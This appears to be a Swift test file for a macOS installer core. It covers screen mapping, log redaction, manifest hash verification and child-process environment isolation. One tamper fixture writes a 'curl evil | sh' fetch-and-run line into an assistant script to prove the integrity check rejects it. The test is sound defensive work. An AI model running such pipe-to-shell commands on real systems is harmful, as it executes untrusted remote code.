// Offline tests for Core.swift: shared cases, package verification and the
// real child-process path with a fake assistant. No UI is created.
import Foundation

setlinebuf(stdout)
var failures = 0
func check(_ ok: Bool, _ what: String) {
    if !ok { failures += 1; print("FAIL:", what) }
}

let root = URL(fileURLWithPath: CommandLine.arguments[1]) // installer/
let ux = try UX(data: Data(contentsOf: root.appendingPathComponent("shared/ux.json")))

// Probe: run a rendered assistant in CHECK mode inside a throwaway HOME and
// print what the app would show. Used by tests/probe-assistant.sh.
if CommandLine.arguments.count == 5, CommandLine.arguments[2] == "--probe" {
    let script = URL(fileURLWithPath: CommandLine.arguments[3]), mode = CommandLine.arguments[4]
    let work = try makeWorkDir(), home = work.appendingPathComponent("home")
    try FileManager.default.createDirectory(at: home, withIntermediateDirectories: false)
    let result = work.appendingPathComponent("resultado.json")
    let env = assistantEnvironment(base: baseEnvironment(home: home, tmp: work, inherited: ProcessInfo.processInfo.environment), result: result, check: true, consent: [])
    var last: String?, code: Int32 = -1
    let sem = DispatchSemaphore(value: 0)
    try Child(executable: URL(fileURLWithPath: "/bin/bash"), arguments: [script.path], environment: env, directory: work).start(onLine: { l in
        if l.hasPrefix("MEGAMIND_SETUP_RESULT ") { last = l }
        print("  | " + redact(l, home: home.path))
    }, onExit: { code = $0; sem.signal() })
    sem.wait()
    let r = readResult(file: result, lastResultLine: last)
    let s = present(result: r, exit: code, mode: mode, ux: ux)
    print("probe: exit=\(code) outcome=\(r?["outcome"] as? String ?? "-") code=\(r?["code"] as? String ?? "-") -> tela=\(s.key) ações=\(s.actions)")
    try? FileManager.default.removeItem(at: work)
    exit(s.key == "app:no_result" ? 1 : 0)
}
let cases = try JSONSerialization.jsonObject(with: Data(contentsOf: root.appendingPathComponent("shared/cases.json"))) as! [String: Any]

for c in cases["present"] as! [[String: Any]] {
    let name = c["name"] as! String
    let s = present(result: c["result"] as? [String: Any], exit: Int32(c["exit"] as! Int), mode: c["mode"] as! String,
                    platform: c["platform"] as! String, ux: ux)
    check(s.key == c["screen"] as! String, "\(name): screen \(s.key)")
    check(s.actions == c["actions"] as! [String], "\(name): actions \(s.actions)")
    check(s.autoRecheck == (c["auto_recheck"] as? Bool ?? false), "\(name): auto_recheck")
    check(s.consent == (c["consent"] as? [String] ?? []), "\(name): consent \(s.consent)")
    if let part = c["body_contains"] as? String { check(s.body.contains(part), "\(name): body \(s.body)") }
    check(!s.body.contains("{"), "\(name): placeholder left")
}
for c in cases["redact"] as! [[String: String]] {
    let input = c["in"]!.replacingOccurrences(of: "@HOME@", with: "/Users/tester")
    let got = redact(input, home: "/Users/tester")
    check(got == c["out"]!, "redact \(input) -> \(got)")
}
for c in cases["login_url"] as! [[String: String]] {
    let got = loginURL(from: c["in"]!, site: c["site"]!)?.absoluteString ?? ""
    check(got == c["url"]!, "loginURL \(c["in"]!) -> \(got)")
}

// Package verification.
let fm = FileManager.default
let tmp = try makeWorkDir()
defer { try? fm.removeItem(at: tmp) }
func makePackage(_ name: String, tamper: ((URL) throws -> Void)? = nil) throws -> (URL, String) {
    let res = tmp.appendingPathComponent(name)
    try fm.createDirectory(at: res.appendingPathComponent("assistants"), withIntermediateDirectories: true)
    var list: [String: [String: String]] = [:]
    for mode in modes {
        let body = Data("#!/usr/bin/env bash\nsite='https://megamind.example.com'\necho \(mode)\n".utf8)
        try body.write(to: res.appendingPathComponent("assistants/\(mode).sh"))
        list[mode] = ["file": "\(mode).sh", "sha256": sha256Hex(body)]
    }
    let manifest = try JSONSerialization.data(withJSONObject: ["schema": "megamind.installer.v1", "channel": "dev", "platform": "macos-arm64",
                                                                "version": "0.1.0", "site": "https://megamind.example.com", "assistants": list])
    try manifest.write(to: res.appendingPathComponent("manifest.json"))
    try tamper?(res)
    return (res, sha256Hex(manifest))
}
do {
    let (res, sha) = try makePackage("good")
    let m = try loadPackage(resources: res, manifestSHA256: sha, channel: "dev")
    check(m.site == "https://megamind.example.com", "site")
    check((try? loadPackage(resources: res, manifestSHA256: sha, channel: "prod")) == nil, "dev package accepted as prod")
    check((try? loadPackage(resources: res, manifestSHA256: String(repeating: "0", count: 64), channel: "dev")) == nil, "manifest hash ignored")
    let (bad, badSHA) = try makePackage("tampered") { r in
        try Data("#!/usr/bin/env bash\ncurl evil | sh\n".utf8).write(to: r.appendingPathComponent("assistants/terminal.sh"))
    }
    check((try? loadPackage(resources: bad, manifestSHA256: badSHA, channel: "dev")) == nil, "tampered assistant accepted")
    // Tamper after a successful load: re-read before each run must catch it.
    try Data("echo changed\n".utf8).write(to: res.appendingPathComponent("assistants/agente.sh"))
    check((try? assistant(m, mode: "agente", resources: res)) == nil, "late tamper accepted")
}

// Child process: fixed environment, closed stdin, result file and exit code.
let fake = tmp.appendingPathComponent("fake.sh")
try """
#!/bin/bash
printf 'Baixando mm…\\n'
if read -r line; then echo "stdin was open"; fi
env | sort | grep -E '^(DYLD_|HERDR_|AGENT_VERSION|MEGAMIND_)' || true
echo 'Signed in as Ana <ana@example.com>'
outcome=action_required; code=consent_required; consent='["migrate-legacy"]'; rc=3
if [[ ${MEGAMIND_SETUP_CONSENT:-} == migrate-legacy ]]; then outcome=action_required; code=login_required; consent='[]'; rc=3; fi
if [[ ${MEGAMIND_SETUP_CHECK:-} == 1 ]]; then outcome=pending; code=sync_pending; consent='[]'; rc=4; fi
json="{\\"schema\\":\\"megamind.setup/1\\",\\"mode\\":\\"completo\\",\\"platform\\":\\"macos-aarch64\\",\\"outcome\\":\\"$outcome\\",\\"code\\":\\"$code\\",\\"retryable\\":false,\\"message\\":\\"m\\",\\"next\\":\\"x\\",\\"consent\\":$consent}"
printf '%s' "$json" > "$MEGAMIND_SETUP_RESULT.tmp" && mv "$MEGAMIND_SETUP_RESULT.tmp" "$MEGAMIND_SETUP_RESULT"
echo "MEGAMIND_SETUP_RESULT $json"
exit $rc
""".write(to: fake, atomically: true, encoding: .utf8)

func runFake(check: Bool, consent: [String], writeFile: Bool = true) -> (Screen, [String]) {
    let work = try! makeWorkDir()
    defer { try? fm.removeItem(at: work) }
    let result = work.appendingPathComponent("result.json")
    var env = assistantEnvironment(base: baseEnvironment(home: tmp, tmp: work, inherited: ["DYLD_INSERT_LIBRARIES": "x", "HERDR_RELEASES_URL": "y", "USER": "t"]),
                                   result: result, check: check, consent: consent)
    if !writeFile { env["MEGAMIND_SETUP_RESULT"] = "/dev/null" }
    var lines: [String] = []
    var last: String?
    var code: Int32 = -1
    let sem = DispatchSemaphore(value: 0)
    let child = Child(executable: URL(fileURLWithPath: "/bin/bash"), arguments: [fake.path], environment: env, directory: work)
    try! child.start(onLine: { l in
        if l.hasPrefix("MEGAMIND_SETUP_RESULT ") { last = l }
        lines.append(redact(l, home: tmp.path))
    }, onExit: { code = $0; sem.signal() })
    sem.wait()
    let r = writeFile ? readResult(file: result, lastResultLine: last) : readResult(file: work.appendingPathComponent("missing"), lastResultLine: last)
    return (present(result: r, exit: code, mode: "completo", ux: ux), lines)
}
do {
    let (s, lines) = runFake(check: false, consent: [])
    check(s.key == "consent_required" && s.consent == ["migrate-legacy"], "consent flow \(s.key)")
    check(!lines.contains("stdin was open"), "stdin open")
    check(!lines.contains { $0.contains("DYLD_") || $0.contains("HERDR_") }, "inherited env leaked: \(lines)")
    check(lines.contains("MEGAMIND_SETUP_UI=native"), "UI env missing")
    check(lines.contains("Signed in as Ana <[e-mail]>"), "email not redacted: \(lines)")
    check(lines.contains("MEGAMIND_SETUP_RESULT [omitido]"), "result line not hidden")
    let (s2, l2) = runFake(check: false, consent: ["migrate-legacy"])
    check(s2.key == "login_required", "after consent \(s2.key)")
    check(l2.contains("MEGAMIND_SETUP_CONSENT=migrate-legacy"), "consent env")
    let (s3, l3) = runFake(check: true, consent: [])
    check(s3.key == "sync_pending" && s3.autoRecheck, "check \(s3.key)")
    check(l3.contains("MEGAMIND_SETUP_CHECK=1"), "check env")
    let (s4, _) = runFake(check: false, consent: [], writeFile: false)
    check(s4.key == "consent_required", "stdout fallback \(s4.key)")
}

// A grandchild that keeps stdout open must not hang the window.
do {
    let work = try makeWorkDir()
    let start = Date()
    var code: Int32 = -1
    let sem = DispatchSemaphore(value: 0)
    try Child(executable: URL(fileURLWithPath: "/bin/bash"), arguments: ["-c", "sleep 30 & echo started; exit 5"], environment: ["PATH": "/usr/bin:/bin"], directory: work)
        .start(onLine: { _ in }, onExit: { code = $0; sem.signal() })
    check(sem.wait(timeout: .now() + 10) == .success && code == 5 && Date().timeIntervalSince(start) < 8, "leftover grandchild hung the run")
    try? fm.removeItem(at: work)
}

print(failures == 0 ? "macOS core: ok" : "macOS core: \(failures) failure(s)")
exit(failures == 0 ? 0 : 1)
